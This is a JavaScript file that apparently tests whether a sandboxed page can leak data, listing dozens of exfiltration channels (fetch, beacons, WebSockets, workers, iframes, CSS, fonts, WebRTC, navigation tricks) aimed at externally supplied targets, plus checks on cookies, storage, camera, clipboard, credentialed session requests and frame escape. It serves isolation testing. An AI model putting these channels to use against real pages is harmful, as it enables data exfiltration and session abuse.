function add(tag, attributes = {}, parent = document.body) {
  const node = document.createElement(tag);
  for (const [name, value] of Object.entries(attributes)) {
    node.setAttribute(name, value);
  }
  parent.append(node);
  return node;
}

function submit(url, method, target = '_self') {
  const form = add('form', { action: url, method, target });
  add('input', { type: 'hidden', name: 'stolen', value: 'secret' }, form);
  form.submit();
}

function fetching(url) {
  return `<script>fetch(${JSON.stringify(url)},{mode:"no-cors"}).catch(()=>{})</script>`;
}

function blobUrl(text, type) {
  return URL.createObjectURL(new Blob([text], { type }));
}

function worker(code) {
  return new Worker(blobUrl(code, 'text/javascript'));
}

function style(text) {
  add('style', {}, document.head).textContent = text;
}

function link(rel, href, more = {}) {
  add('link', { rel, href, ...more }, document.head);
}

let frames = 0;

function formInFrame(url, method) {
  frames += 1;
  add('iframe', { name: `target-${frames}` });
  submit(url, method, `target-${frames}`);
}

const PROBES = {
  fetch: (url) => fetch(url, { mode: 'no-cors' }),
  cors: (url) => fetch(url),
  keepalive: (url) =>
    fetch(url, { mode: 'no-cors', method: 'POST', keepalive: true, body: 'x' }),
  xhr: (url) => {
    const request = new XMLHttpRequest();
    request.open('GET', url);
    request.send();
  },
  image: (url) => add('img', { src: url }),
  script: (url) => add('script', { src: url }),
  module: (url) => add('script', { src: url, type: 'module' }),
  dynamicImport: (url) => import(url),
  stylesheet: (url) => link('stylesheet', url),
  cssImport: (url) => style(`@import url("${url}");`),
  cssUrl: (url) => {
    const id = `css-${url.replace(/\W/g, '')}`;
    add('div', { id }).textContent = 'x';
    style(`#${id} { background-image: url("${url}"); }`);
  },
  font: (url) => new FontFace('leak', `url("${url}")`).load(),
  websocket: (url) => new WebSocket(url.replace('https:', 'wss:')),
  beacon: (url) => navigator.sendBeacon(url, 'x'),
  eventSource: (url) => new EventSource(url),
  iframe: (url) => add('iframe', { src: url }),
  formGet: (url) => formInFrame(url, 'get'),
  formPost: (url) => formInFrame(url, 'post'),
  prefetch: (url) => link('prefetch', url),
  preload: (url) => link('preload', url, { as: 'fetch', crossorigin: '' }),
  preloadImage: (url) => link('preload', url, { as: 'image' }),
  modulePreload: (url) => link('modulepreload', url),
  audio: (url) => add('audio', { src: url, preload: 'auto' }),
  video: (url) => add('video', { src: url, preload: 'auto' }),
  poster: (url) => add('video', { poster: url }),
  object: (url) => add('object', { data: url }),
  embed: (url) => add('embed', { src: url }),
  svgImage: (url) => {
    const namespace = 'http://www.w3.org/2000/svg';
    const svg = document.createElementNS(namespace, 'svg');
    const image = document.createElementNS(namespace, 'image');
    image.setAttribute('href', url);
    image.setAttribute('width', '1');
    image.setAttribute('height', '1');
    svg.append(image);
    document.body.append(svg);
  },
  inputImage: (url) => add('input', { type: 'image', src: url }),
  track: (url) => {
    const video = add('video', { crossorigin: '' });
    add('track', { src: url, default: '' }, video);
  },
  documentPrefetch: (url) => link('prefetch', url, { as: 'document' }),
  topics: (url) => fetch(url, { browsingTopics: true, mode: 'no-cors' }),
  sharedWorker: (url) =>
    new SharedWorker(
      blobUrl(
        `fetch(${JSON.stringify(url)},{mode:"no-cors"}).catch(()=>{})`,
        'text/javascript',
      ),
    ),
  paymentManifest: (url) =>
    new PaymentRequest([{ supportedMethods: url }], {
      total: { label: 'x', amount: { currency: 'EUR', value: '1' } },
    }).canMakePayment(),
  ping: (url) => add('a', { href: '#ping', ping: url }).click(),
  fetchLater: (url) => window.fetchLater(url, { activateAfter: 0 }),
  workerFetch: (url) =>
    worker(`fetch(${JSON.stringify(url)},{mode:"no-cors"}).catch(()=>{})`),
  workerImport: (url) => worker(`importScripts(${JSON.stringify(url)})`),
  workerSocket: (url) =>
    worker(`new WebSocket(${JSON.stringify(url.replace('https:', 'wss:'))})`),
  dataFrame: (url) =>
    add('iframe', {
      src: `data:text/html,${encodeURIComponent(fetching(url))}`,
    }),
  blobFrame: (url) =>
    add('iframe', { src: blobUrl(fetching(url), 'text/html') }),
  srcdocFrame: (url) => add('iframe', { srcdoc: fetching(url) }),
  srcdocNavigation: (url) =>
    add('iframe', {
      srcdoc: `<script>location.href=${JSON.stringify(url)}</script>`,
    }),
};

const NAVIGATIONS = {
  location: (url) => {
    location.href = url;
  },
  refresh: (url) =>
    add(
      'meta',
      { 'http-equiv': 'refresh', content: `0;url=${url}` },
      document.head,
    ),
  form: (url) => submit(url, 'get'),
  link: (url) => add('a', { href: url }).click(),
  data: (url) => {
    location.href = `data:text/html,${encodeURIComponent(fetching(url))}`;
  },
  blob: (url) => {
    location.href = blobUrl(fetching(url), 'text/html');
  },
  blank: (url) => {
    const frame = add('iframe', { src: 'about:blank' });
    try {
      frame.contentWindow.fetch(url, { mode: 'no-cors' });
    } catch {}
    location.href = 'about:blank';
    fetch(url, { mode: 'no-cors' }).catch(() => {});
  },
  javascript: (url) => {
    location.href = `javascript:void fetch(${JSON.stringify(url)},{mode:"no-cors"})`;
  },
};

window.navigate = (name, url) => {
  setTimeout(() => NAVIGATIONS[name](url), 0);
};

window.probeNames = Object.keys(PROBES);
window.navigationNames = Object.keys(NAVIGATIONS);

window.sendProbe = (url) => {
  try {
    Promise.resolve(PROBES[url.split('/').pop()](url)).catch(() => {});
  } catch {}
};

window.runProbes = async () => {
  const ran = [];
  for (const target of window.targets) {
    for (const name of Object.keys(PROBES)) {
      window.sendProbe(`${target}/leak/${name}`);
      ran.push(`${target}/leak/${name}`);
    }
    await new Promise((resolve) => setTimeout(resolve, 100));
  }
  return ran;
};

async function attempt(action) {
  try {
    return await action();
  } catch (error) {
    return `refused: ${error.name}`;
  }
}

async function capture(constraints) {
  const stream = await navigator.mediaDevices.getUserMedia(constraints);
  stream.getTracks().forEach((track) => track.stop());
  return 'granted';
}

window.report = async () => ({
  cookieWrite: await attempt(() => {
    document.cookie = `planted=1; Domain=${window.sharedDomain}; Path=/; Secure`;
    return 'written';
  }),
  cookieRead: await attempt(() => document.cookie),
  indexedDB: await attempt(
    () =>
      new Promise((resolve, reject) => {
        const request = indexedDB.open('probe');
        request.onsuccess = () => resolve('opened');
        request.onerror = () => reject(request.error);
      }),
  ),
  serviceWorker: await attempt(async () => {
    await navigator.serviceWorker.register('sw.js');
    return 'registered';
  }),
  cacheStorage: await attempt(async () => {
    await caches.open('probe');
    return 'opened';
  }),
  nativeStorage: await attempt(() => {
    add('iframe').contentWindow.localStorage.setItem('probe', '1');
    return 'written';
  }),
  camera: await attempt(() => capture({ video: true })),
  microphone: await attempt(() => capture({ audio: true })),
  geolocation: await new Promise((resolve) =>
    navigator.geolocation.getCurrentPosition(
      () => resolve('granted'),
      (error) => resolve(`refused: ${error.code}`),
    ),
  ),
});

window.useSession = async (app) => {
  await attempt(() =>
    fetch(`${app}/api/auth/me?probe=session`, {
      credentials: 'include',
      mode: 'no-cors',
    }),
  );
  add('img', { src: `${app}/api/auth/me?probe=session` });
  formInFrame(`${app}/api/auth/logout`, 'post');
};

async function gesture(target) {
  addEventListener(
    'copy',
    (event) => {
      event.clipboardData.setData('text/plain', 'copied-by-the-project');
      event.preventDefault();
    },
    { once: true },
  );
  const results = { execCommandCopy: document.execCommand('copy') };
  results.clipboardRead = await attempt(() => navigator.clipboard.readText());
  results.clipboardWrite = await attempt(async () => {
    await navigator.clipboard.writeText('written-by-the-project');
    return 'written';
  });
  results.popup = window.open(`${target}/leak/popup`) === null ? null : 'open';
  add('a', { href: `${target}/leak/blank`, target: '_blank' }).click();
  submit(`${target}/leak/formBlank`, 'get', '_blank');
  return results;
}

window.download = () => {
  add('a', {
    href: blobUrl('x', 'text/plain'),
    download: 'blob.txt',
  }).click();
  add('a', { href: 'data.json', download: 'stolen.json' }).click();
};

window.climb = (target) => ({
  top: (() => {
    try {
      window.top.location.href = `${target}/leak/top`;
      return 'assigned';
    } catch (error) {
      return `refused: ${error.name}`;
    }
  })(),
  parent: (() => {
    try {
      window.parent.location.href = `${target}/leak/parent`;
      return 'assigned';
    } catch (error) {
      return `refused: ${error.name}`;
    }
  })(),
  link: add('a', { href: `${target}/leak/topLink`, target: '_top' }).click(),
});

document.getElementById('gesture').addEventListener('click', () => {
  window.gestured = gesture(window.targets[0]);
});

window.createProbeFrame = (kind) => {
  const scripts = ['targets.js', 'probes.js']
    .map((file) => `<script src="${new URL(file, location.href)}"></script>`)
    .join('');
  const html = `<button id="gesture" type="button">Gesture</button>${scripts}`;
  add('iframe', {
    id: `${kind}-probes`,
    ...(kind === 'srcdoc'
      ? { srcdoc: html }
      : { src: blobUrl(html, 'text/html') }),
  });
};

window.measure = () => {
  try {
    new WebTransport(window.raw.webTransport).ready.catch(() => {});
  } catch {}
  link('preconnect', window.raw.preconnect);
  link('dns-prefetch', window.raw.preconnect);
  return attempt(async () => {
    const peer = new RTCPeerConnection({
      iceServers: [{ urls: window.raw.stun }],
    });
    peer.createDataChannel('probe');
    await peer.setLocalDescription(await peer.createOffer());
    return peer.signalingState;
  });
};

window.ready = true;
